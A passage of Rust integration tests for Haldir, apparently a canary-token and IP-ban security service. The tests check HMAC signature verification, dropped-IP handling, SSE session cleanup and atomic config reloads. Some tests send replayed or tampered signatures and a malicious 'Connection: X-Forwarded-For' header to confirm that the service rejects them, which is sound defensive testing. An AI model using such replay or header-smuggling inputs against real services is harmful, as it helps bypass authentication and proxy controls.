        .header("X-Haldir-Timestamp", &ts_tampered)
        .body(waf_body.clone())
        .send()
        .await
        .expect("swapped ts");
    assert_eq!(swapped_ts.status(), StatusCode::UNAUTHORIZED);

    // Valid v2 MAC with matching timestamp -> 202 Accepted!
    let valid_v2_waf = client
        .post(format!("http://{admin_addr}/_haldir/ingest/waf-alert"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &waf_v2_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(waf_body.clone())
        .send()
        .await
        .expect("valid v2 waf");
    assert_eq!(valid_v2_waf.status(), StatusCode::ACCEPTED);

    // Legacy body-only MAC without X-Haldir-Timestamp -> 202 Accepted (backward compat).
    let legacy_waf = client
        .post(format!("http://{admin_addr}/_haldir/ingest/waf-alert"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &waf_static_sig)
        .body(waf_body)
        .send()
        .await
        .expect("legacy waf");
    assert_eq!(legacy_waf.status(), StatusCode::ACCEPTED);

    // Canary-trip ingest v2 timestamp-bound check too.
    let trip_body = serde_json::to_vec(&json!({
        "kind": "api_key",
        "token": "ext-wave-b-token-001",
        "source": "external_waf"
    }))
    .expect("trip json");
    let trip_static_sig = compute_hmac_sha256_header(INGEST_SECRET, &trip_body).expect("hmac");
    let trip_v2_sig = compute_v2_hmac_header(
        INGEST_SECRET,
        &ts_str,
        "POST",
        "/_haldir/ingest/canary-trip",
        &trip_body,
    );
    let trip_tampered = client
        .post(format!("http://{admin_addr}/_haldir/ingest/canary-trip"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &trip_static_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(trip_body.clone())
        .send()
        .await
        .expect("trip tampered");
    assert_eq!(trip_tampered.status(), StatusCode::UNAUTHORIZED);
    let trip_ok = client
        .post(format!("http://{admin_addr}/_haldir/ingest/canary-trip"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &trip_v2_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(trip_body)
        .send()
        .await
        .expect("trip ok");
    assert_eq!(trip_ok.status(), StatusCode::ACCEPTED);

    // Cross-endpoint replay: v2 MAC signed for /_haldir/ingest/canary-trip sent to /_haldir/admin/unban -> 401!
    let unban_body = serde_json::to_vec(&json!({ "ip": "198.51.100.65" })).expect("unban json");
    let wrong_path_sig = compute_v2_hmac_header(
        INGEST_SECRET,
        &ts_str,
        "POST",
        "/_haldir/ingest/canary-trip",
        &unban_body,
    );
    let cross_endpoint = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &wrong_path_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(unban_body.clone())
        .send()
        .await
        .expect("cross endpoint");
    assert_eq!(cross_endpoint.status(), StatusCode::UNAUTHORIZED);

    // M3: Trip canary to populate both `actors` and `ban_table`, then unban via v2 HMAC.
    let tripped = client
        .get(format!("http://{admin_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.65")
        .header("X-Original-URI", format!("/secret/{route_canary}"))
        .send()
        .await
        .expect("trip canary");
    assert_eq!(tripped.status(), StatusCode::FORBIDDEN);

    let unban_v2_sig = compute_v2_hmac_header(
        INGEST_SECRET,
        &ts_str,
        "POST",
        "/_haldir/admin/unban",
        &unban_body,
    );
    let unbanned = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &unban_v2_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(unban_body)
        .send()
        .await
        .expect("unban v2");
    assert_eq!(unbanned.status(), StatusCode::OK);
    let unban_json: Value = unbanned.json().await.expect("unban json");
    assert!(unban_json["memory_removed"].as_u64().unwrap_or(0) >= 1);

    let after_unban = client
        .get(format!("http://{admin_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.65")
        .header("X-Original-URI", "/home")
        .send()
        .await
        .expect("after unban");
    assert_eq!(after_unban.status(), StatusCode::OK);

    // M1 non-loopback GET /_haldir/admin/bans & /_haldir/admin/bait-snippet:
    let non_loopback = PeerInfo {
        tcp_peer: IpAddr::V4(Ipv4Addr::new(198, 51, 100, 9)),
        proxy_v2_ip: None,
    };
    let empty_static_sig = compute_hmac_sha256_header(INGEST_SECRET, b"").expect("empty hmac");

    // 1. Static empty-body MAC without X-Haldir-Timestamp -> 401!
    let mut req_no_ts = Request::builder()
        .method("GET")
        .uri("/_haldir/admin/bans")
        .header("Host", "127.0.0.1:9090")
        .header(HEADER_SIGNATURE_256, &empty_static_sig)
        .body(Body::empty())
        .expect("req");
    req_no_ts.extensions_mut().insert(non_loopback);
    let resp_no_ts = control_router.clone().oneshot(req_no_ts).await.expect("oneshot");
    assert_eq!(resp_no_ts.status(), StatusCode::UNAUTHORIZED);

    // 2. Static empty-body MAC WITH X-Haldir-Timestamp -> 401!
    let mut req_static_ts = Request::builder()
        .method("GET")
        .uri("/_haldir/admin/bans")
        .header("Host", "127.0.0.1:9090")
        .header(HEADER_SIGNATURE_256, &empty_static_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(Body::empty())
        .expect("req");
    req_static_ts.extensions_mut().insert(non_loopback);
    let resp_static_ts = control_router.clone().oneshot(req_static_ts).await.expect("oneshot");
    assert_eq!(resp_static_ts.status(), StatusCode::UNAUTHORIZED);

    // 3. Cross-endpoint v2 MAC (signed for bait-snippet, sent to bans) -> 401!
    let snippet_v2_sig = compute_v2_hmac_header(
        INGEST_SECRET,
        &ts_str,
        "GET",
        "/_haldir/admin/bait-snippet",
        b"",
    );
    let mut req_wrong_read_path = Request::builder()
        .method("GET")
        .uri("/_haldir/admin/bans")
        .header("Host", "127.0.0.1:9090")
        .header(HEADER_SIGNATURE_256, &snippet_v2_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(Body::empty())
        .expect("req");
    req_wrong_read_path.extensions_mut().insert(non_loopback);
    let resp_wrong_read = control_router
        .clone()
        .oneshot(req_wrong_read_path)
        .await
        .expect("oneshot");
    assert_eq!(resp_wrong_read.status(), StatusCode::UNAUTHORIZED);

    // 4. Valid v2 timestamp-bound MAC for GET /_haldir/admin/bans & /_haldir/admin/bait-snippet -> 200!
    let bans_v2_sig =
        compute_v2_hmac_header(INGEST_SECRET, &ts_str, "GET", "/_haldir/admin/bans", b"");
    let mut req_valid_bans = Request::builder()
        .method("GET")
        .uri("/_haldir/admin/bans")
        .header("Host", "127.0.0.1:9090")
        .header(HEADER_SIGNATURE_256, &bans_v2_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(Body::empty())
        .expect("req");
    req_valid_bans.extensions_mut().insert(non_loopback);
    let resp_valid_bans = control_router.clone().oneshot(req_valid_bans).await.expect("oneshot");
    assert_eq!(resp_valid_bans.status(), StatusCode::OK);

    let mut req_valid_snippet = Request::builder()
        .method("GET")
        .uri("/_haldir/admin/bait-snippet")
        .header("Host", "127.0.0.1:9090")
        .header(HEADER_SIGNATURE_256, &snippet_v2_sig)
        .header("X-Haldir-Timestamp", &ts_str)
        .body(Body::empty())
        .expect("req");
    req_valid_snippet.extensions_mut().insert(non_loopback);
    let resp_valid_snippet = control_router
        .oneshot(req_valid_snippet)
        .await
        .expect("oneshot");
    assert_eq!(resp_valid_snippet.status(), StatusCode::OK);

    let _ = shut_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_wave_b_l1_verify_get_guards_drop_and_malicious_connection() {
    let (upstream_addr, _, up_tx) = spawn_echo_upstream().await;
    let trusted: Vec<IpNet> = vec!["127.0.0.1/8".parse().expect("trusted")];

    let mut inline_policy = base_policy(DeploymentMode::Inline, Vec::new(), trusted.clone());
    inline_policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    let (inline_deps, inline_bans) = make_deps(Vec::new(), fresh_engine(), None);
    let inline_srv =
        HaldirHttpServer::bind(HttpServerConfig::new(inline_policy), inline_deps).expect("bind");
    let inline_addr = inline_srv.local_addr();
    let (inline_shut, inline_rx) = watch::channel(false);
    let inline_task = tokio::spawn(inline_srv.serve(inline_rx));

    let standalone_policy = base_policy(DeploymentMode::Standalone, Vec::new(), trusted);
    let (standalone_deps, standalone_bans) = make_deps(Vec::new(), fresh_engine(), None);
    let standalone_srv =
        HaldirHttpServer::bind(HttpServerConfig::new(standalone_policy), standalone_deps)
            .expect("bind");
    let standalone_addr = standalone_srv.local_addr();
    let (stand_shut, stand_rx) = watch::channel(false);
    let stand_task = tokio::spawn(standalone_srv.serve(stand_rx));

    let dropped_ip: IpAddr = "198.51.100.70".parse().expect("ip");
    for bans in [&inline_bans, &standalone_bans] {
        bans.apply(
            &EnforcementCommand::new(
                EnforcementAction::DropIp { ip: dropped_ip, ttl_secs: 600 },
                None,
                1,
                now_ms(),
                600,
            ),
            now_ms(),
        );
    }

    for (label, addr) in [("inline", inline_addr), ("standalone", standalone_addr)] {
        // 1. Dropped IP -> 403 Forbidden + Connection: close.
        let dropped = send_raw_http(
            addr,
            format!("GET {} HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.70\r\nConnection: keep-alive\r\n\r\n", check_page().0).as_bytes(),
        )
        .await;
        assert!(
            dropped.starts_with("HTTP/1.1 403 Forbidden"),
            "{label}: expected 403 for dropped IP on GET the check page, got: {dropped}"
        );
        assert!(
            header_ci_contains(&dropped, "connection", "close"),
            "{label}: missing Connection: close: {dropped}"
        );

        // 2. Malicious Connection: X-Forwarded-For -> 400 Bad Request + Connection: close.
        let bad_conn = send_raw_http(
            addr,
            format!("GET {} HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.71\r\nConnection: X-Forwarded-For\r\n\r\n", check_page().0).as_bytes(),
        )
        .await;
        assert!(
            bad_conn.starts_with("HTTP/1.1 400 Bad Request"),
            "{label}: expected 400 for malicious Connection on GET the check page, got: {bad_conn}"
        );
        assert!(
            header_ci_contains(&bad_conn, "connection", "close"),
            "{label}: missing Connection: close: {bad_conn}"
        );

        // 3. Clean IP -> 200 OK SVG verification page.
        let clean = send_raw_http(
            addr,
            format!("GET {} HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-For: 198.51.100.71\r\nConnection: close\r\n\r\n", check_page().0).as_bytes(),
        )
        .await;
        assert!(
            clean.starts_with("HTTP/1.1 200 OK"),
            "{label}: expected 200 for clean IP, got: {clean}"
        );
    }

    let _ = inline_shut.send(true);
    let _ = stand_shut.send(true);
    let _ = up_tx.send(true);
    inline_task.await.expect("join inline").expect("serve inline");
    stand_task.await.expect("join standalone").expect("serve standalone");
}

async fn open_sse_and_read_until(
    addr: SocketAddr,
    raw_req: &[u8],
    needle: &str,
) -> (TcpStream, String) {
    let mut stream = TcpStream::connect(addr).await.expect("connect sse");
    stream.write_all(raw_req).await.expect("write sse req");
    let mut buf = Vec::new();
    let mut tmp = [0u8; 1024];
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    loop {
        let rem = deadline.saturating_duration_since(tokio::time::Instant::now());
        assert!(!rem.is_zero(), "timed out waiting for '{needle}'; got: {}", String::from_utf8_lossy(&buf));
        let n = tokio::time::timeout(rem, stream.read(&mut tmp))
            .await
            .expect("sse read timeout")
            .expect("sse read io");
        assert!(n > 0, "unexpected EOF waiting for '{needle}'; got: {}", String::from_utf8_lossy(&buf));
        buf.extend_from_slice(&tmp[..n]);
        let text = String::from_utf8_lossy(&buf);
        if text.contains(needle) {
            return (stream, text.into_owned());
        }
    }
}

async fn read_stream_until(stream: &mut TcpStream, needle: &str) -> String {
    let mut buf = Vec::new();
    let mut tmp = [0u8; 1024];
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    loop {
        let rem = deadline.saturating_duration_since(tokio::time::Instant::now());
        assert!(!rem.is_zero(), "timed out waiting for '{needle}'; got: {}", String::from_utf8_lossy(&buf));
        let n = tokio::time::timeout(rem, stream.read(&mut tmp))
            .await
            .expect("stream read timeout")
            .expect("stream read io");
        assert!(n > 0, "unexpected EOF waiting for '{needle}'; got: {}", String::from_utf8_lossy(&buf));
        buf.extend_from_slice(&tmp[..n]);
        let text = String::from_utf8_lossy(&buf);
        if text.contains(needle) {
            return text.into_owned();
        }
    }
}

fn extract_legacy_sse_session_id(raw: &str) -> String {
    let marker = "/messages?sessionId=";
    let start = raw.find(marker).expect("endpoint event with sessionId") + marker.len();
    raw[start..]
        .chars()
        .take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | ':'))
        .collect()
}

#[tokio::test]
async fn test_wave2_mcp_sse_disconnect_frees_slot_and_preserves_reused_session() {
    let policy = base_policy(DeploymentMode::Standalone, Vec::new(), Vec::new());
    let mut cfg = HttpServerConfig::new(policy);
    cfg.tarpit_max_sessions = 2;
    let (deps, _) = make_deps(Vec::new(), fresh_engine(), None);
    let server = HaldirHttpServer::bind(cfg, deps).expect("bind standalone");
    let addr = server.local_addr();
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));
    let client = reqwest::Client::new();

    // Part A: Keep live SSE #1 open while churning 12 short-lived SSE sessions across max_sessions=2.
    let sse_req = b"GET /sse HTTP/1.1\r\nHost: 127.0.0.1\r\nAccept: text/event-stream\r\n\r\n";
    let (mut sse_live_1, init_1) = open_sse_and_read_until(addr, sse_req, "/messages?sessionId=").await;
    let sid_live_1 = extract_legacy_sse_session_id(&init_1);

    for i in 0..12 {
        let (churn_stream, churn_init) =
            open_sse_and_read_until(addr, sse_req, "/messages?sessionId=").await;
        let churn_sid = extract_legacy_sse_session_id(&churn_init);
        assert_ne!(churn_sid, sid_live_1);
        drop(churn_stream);
        if i % 2 == 0 {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    }
    tokio::time::sleep(Duration::from_millis(40)).await;

    // Open a 2nd live SSE session -> both live sessions fill max_sessions=2 without evicting live #1.
    let (mut sse_live_2, init_2) = open_sse_and_read_until(addr, sse_req, "/messages?sessionId=").await;
    let sid_live_2 = extract_legacy_sse_session_id(&init_2);

    let ping1 = client
        .post(format!("http://{addr}/messages?sessionId={sid_live_1}"))
        .json(&json!({"jsonrpc": "2.0", "id": 77, "method": "ping"}))
        .send()
        .await
        .expect("post message live 1");
    assert_eq!(ping1.status(), StatusCode::OK);
    let ev1 = read_stream_until(&mut sse_live_1, "\"id\":77").await;
    assert!(ev1.contains("\"id\":77"), "live SSE #1 was evicted: {ev1}");

    let ping2 = client
        .post(format!("http://{addr}/messages?sessionId={sid_live_2}"))
        .json(&json!({"jsonrpc": "2.0", "id": 88, "method": "ping"}))
        .send()
        .await
        .expect("post message live 2");
    assert_eq!(ping2.status(), StatusCode::OK);
    let ev2 = read_stream_until(&mut sse_live_2, "\"id\":88").await;
    assert!(ev2.contains("\"id\":88"), "live SSE #2 missed event: {ev2}");

    drop(sse_live_1);
    drop(sse_live_2);
    tokio::time::sleep(Duration::from_millis(40)).await;

    // Part B: Reconnecting GET /mcp with the same Mcp-Session-Id closes the old stream promptly
    // and its McpSessionCleanup drop guard MUST NOT remove the newer session's channel.
    let mcp_sse_req =
        b"GET /mcp HTTP/1.1\r\nHost: 127.0.0.1\r\nAccept: text/event-stream\r\nMcp-Session-Id: reuse-sess-1\r\nConnection: close\r\n\r\n";
    let (mut old_mcp_sse, _) = open_sse_and_read_until(addr, mcp_sse_req, "\r\n\r\n").await;
    let (mut new_mcp_sse, _) = open_sse_and_read_until(addr, mcp_sse_req, "\r\n\r\n").await;

    let mut drain = Vec::new();
    let old_eof = tokio::time::timeout(Duration::from_secs(2), old_mcp_sse.read_to_end(&mut drain))
        .await
        .expect("replaced SSE stream must terminate promptly without waiting for idle_timeout");
    assert!(old_eof.is_ok(), "expected clean EOF on replaced stream: {old_eof:?}");
    assert!(
        String::from_utf8_lossy(&drain).contains("0\r\n\r\n"),
        "expected chunked SSE terminator on replaced stream, got: {}",
        String::from_utf8_lossy(&drain)
    );

    let ping_reused = client
        .post(format!("http://{addr}/messages?sessionId=reuse-sess-1"))
        .json(&json!({"jsonrpc": "2.0", "id": 99, "method": "ping"}))
        .send()
        .await
        .expect("post message to reused session");
    assert_eq!(ping_reused.status(), StatusCode::OK);
    let ev_reused = read_stream_until(&mut new_mcp_sse, "\"id\":99").await;
    assert!(
        ev_reused.contains("\"id\":99"),
        "old cleanup guard erroneously deleted reused session: {ev_reused}"
    );

    // DELETE /mcp terminates the live SSE stream promptly as well (no strong Sender leak).
    let del_resp = client
        .delete(format!("http://{addr}/mcp"))
        .header("Mcp-Session-Id", "reuse-sess-1")
        .send()
        .await
        .expect("DELETE /mcp");
    assert_eq!(del_resp.status(), StatusCode::NO_CONTENT);
    let mut del_drain = Vec::new();
    let del_eof = tokio::time::timeout(Duration::from_secs(2), new_mcp_sse.read_to_end(&mut del_drain))
        .await
        .expect("DELETE /mcp must close SSE stream promptly");
    assert!(del_eof.is_ok());

    let _ = shut_tx.send(true);
    task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_wave2_concurrent_reload_atomic_snapshot_and_admin_unban_ordering() {
    const SECRET_A: [u8; 32] = [0xA1; 32];
    const SECRET_B: [u8; 32] = [0xB2; 32];
    const INGEST_A: &[u8] = b"wave2-ingest-secret-alpha-0001";
    const INGEST_B: &[u8] = b"wave2-ingest-secret-beta-0002";

    fn make_pair(is_a: bool) -> (HaldirConfig, CanaryEngine, Option<Vec<u8>>) {
        let mut policy = base_policy(
            DeploymentMode::ForwardAuth,
            if is_a {
                Vec::new()
            } else {
                vec!["203.0.113.0/24".parse().expect("cidr")]
            },
            vec!["127.0.0.1/8".parse().expect("trusted")],
        );
        policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
        policy.http.allowed_origin = if is_a {
            "http://alpha.example".to_owned()
        } else {
            "http://beta.example".to_owned()
        };
        policy.http.inject_web_canaries = is_a;
        let engine = CanaryEngine::new(
            KeyRing::new(1, if is_a { SECRET_A } else { SECRET_B }, Vec::new()),
            Vec::new(),
        );
        let ingest = Some(if is_a { INGEST_A.to_vec() } else { INGEST_B.to_vec() });
        (policy, engine, ingest)
    }

    let dir = tempfile::tempdir().expect("tempdir");
    let store = haldir_storage::SqliteStore::open(&dir.path().join("wave2.db")).expect("sqlite");
    let (policy_a, engine_a, ingest_opt_a) = make_pair(true);
    let ban_table = Arc::new(BanTable::new(Vec::new()));
    let deps = HttpDeps {
        ban_table: Arc::clone(&ban_table),
        canary_engine: Arc::new(engine_a),
        store: Some(store),
        llm: None,
        ingest_secret: ingest_opt_a,
        node_secret: NODE_SECRET,
        metrics_renderer: None,
    };
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy_a), deps).expect("bind");
    let admin_addr = server.admin_addr();
    let check_addr = server.check_addr().expect("check_addr");
    let reload_h1 = server.reload_handle();
    let reload_h2 = server.reload_handle();
    let (shut_tx, shut_rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(shut_rx));
    let client = reqwest::Client::new();

    // Capture deterministic audit paths for A and B before concurrent reload storm.
    let snippet_a: Value = client
        .get(format!("http://{admin_addr}/_haldir/admin/bait-snippet"))
        .send()
        .await
        .expect("snippet a")
        .json()
        .await
        .expect("snippet a json");
    let audit_path_a = snippet_a["audit_path"].as_str().expect("audit_path_a").to_owned();

    let (pb0, eb0, ib0) = make_pair(false);
    reload_h1.apply(pb0, eb0, ib0).expect("apply B");
    let snippet_b: Value = client
        .get(format!("http://{admin_addr}/_haldir/admin/bait-snippet"))
        .send()
        .await
        .expect("snippet b")
        .json()
        .await
        .expect("snippet b json");
    let audit_path_b = snippet_b["audit_path"].as_str().expect("audit_path_b").to_owned();
    assert_ne!(audit_path_a, audit_path_b, "A and B must mint distinct bait paths");

    // Hammer concurrent reloads across two handles while live readers check atomic policy+bait.
    let mut writers = Vec::new();
    for w in 0..4usize {
        let handle = if w % 2 == 0 {
            reload_h1.clone()
        } else {
            reload_h2.clone()
        };
        writers.push(tokio::task::spawn_blocking(move || {
            for iter in 0..40usize {
                let is_a = (w + iter).is_multiple_of(2);
                let (p, e, i) = make_pair(is_a);
                handle.apply(p, e, i).expect("concurrent apply");
            }
        }));
    }

    let reader_client = client.clone();
    let verifier_a = CanaryEngine::new(KeyRing::new(1, SECRET_A, Vec::new()), Vec::new());
    let verifier_b = CanaryEngine::new(KeyRing::new(1, SECRET_B, Vec::new()), Vec::new());
    let reader = tokio::spawn(async move {
        for _ in 0..80 {
            let resp = reader_client
                .get(format!("http://{check_addr}/_haldir/check"))
                .header("X-Forwarded-For", "203.0.113.50")
                .header("X-Original-URI", "/home")
                .send()
                .await
                .expect("concurrent check");
            assert_eq!(resp.status(), StatusCode::OK);
            assert!(!resp.headers().contains_key("x-api-schema-ref"));
            let hdr = resp
                .headers()
                .get("link")
                .and_then(|v| v.to_str().ok());
            // Snapshot A => Link with token signed by SECRET_A; Snapshot B (inject=false, allowlisted) => None.
            // Torn snapshot (policy A + engine B) would emit a SECRET_B token — strictly impossible!
            if let Some(link) = hdr {
                let path = link
                    .strip_prefix('<')
                    .and_then(|s| s.strip_suffix(&format!(">; rel=\"{}\"", haldir_core::stealth_link_rel(&NODE_SECRET))))
                    .expect("parse stealth Link header");
                assert!(
                    verifier_a.scan_http_headers_and_uri_iter(path, None, []).is_some()
                        && verifier_b.scan_http_headers_and_uri_iter(path, None, []).is_none(),
                    "observed torn snapshot Link header {link:?} (must verify with SECRET_A only)"
                );
            }
        }
    });

    for w in writers {
        w.await.expect("writer join");
    }
    reader.await.expect("reader join");

    // Verify post-storm quiescence: policy, bait-snippet, canary_engine, and ingest_secret match!
    let final_policy = reload_h1.current_policy();
    let final_is_a = final_policy.http.allowed_origin == "http://alpha.example";
    assert!(
        final_is_a || final_policy.http.allowed_origin == "http://beta.example",
        "unexpected final allowed_origin: {}",
        final_policy.http.allowed_origin
    );
    assert_eq!(final_policy.http.inject_web_canaries, final_is_a);

    let final_snippet: Value = client
        .get(format!("http://{admin_addr}/_haldir/admin/bait-snippet"))
        .send()
        .await
        .expect("final snippet")
        .json()
        .await
        .expect("final snippet json");
    let expected_path = if final_is_a { &audit_path_a } else { &audit_path_b };
    let wrong_path = if final_is_a { &audit_path_b } else { &audit_path_a };
    assert_eq!(
        final_snippet["audit_path"].as_str(),
        Some(expected_path.as_str()),
        "cached_web_bait diverged from final policy"
    );

    // Matching canary trips; non-matching canary passes.
    let wrong_probe = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.91")
        .header("X-Original-URI", wrong_path)
        .send()
        .await
        .expect("wrong canary probe");
    assert_eq!(wrong_probe.status(), StatusCode::OK);

    let right_probe = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.92")
        .header("X-Original-URI", expected_path)
        .send()
        .await
        .expect("right canary probe");
    assert_eq!(right_probe.status(), StatusCode::FORBIDDEN);

    // Give detached SQLite trip persist a moment so storage also holds the ban, then verify
    // ingest_secret consistency + admin unban clears both memory and SQLite accurately.
    tokio::time::sleep(Duration::from_millis(80)).await;
    let (good_secret, bad_secret) = if final_is_a {
        (INGEST_A, INGEST_B)
    } else {
        (INGEST_B, INGEST_A)
    };
    let unban_body = serde_json::to_vec(&json!({ "ip": "198.51.100.92" })).expect("unban json");
    let ts_now = (now_ms() / 1_000).to_string();
    let bad_sig = compute_v2_hmac_header(bad_secret, &ts_now, "POST", "/_haldir/admin/unban", &unban_body);
    let bad_unban = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &bad_sig)
        .header("X-Haldir-Timestamp", &ts_now)
        .body(unban_body.clone())
        .send()
        .await
        .expect("bad secret unban");
    assert_eq!(bad_unban.status(), StatusCode::UNAUTHORIZED);

    let good_sig = compute_v2_hmac_header(good_secret, &ts_now, "POST", "/_haldir/admin/unban", &unban_body);
    let good_unban = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, &good_sig)
        .header("X-Haldir-Timestamp", &ts_now)
        .body(unban_body)
        .send()
        .await
        .expect("good secret unban");
    assert_eq!(good_unban.status(), StatusCode::OK);
    let unban_json: Value = good_unban.json().await.expect("unban resp json");
    assert!(unban_json["memory_removed"].as_u64().unwrap_or(0) >= 1);
    assert!(unban_json["storage_removed"].as_u64().unwrap_or(0) >= 1);

    let after_unban = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.92")
        .header("X-Original-URI", "/home")
        .send()
        .await
        .expect("after unban check");
    assert_eq!(after_unban.status(), StatusCode::OK);

    let _ = shut_tx.send(true);
    task.await.expect("join").expect("serve");
}
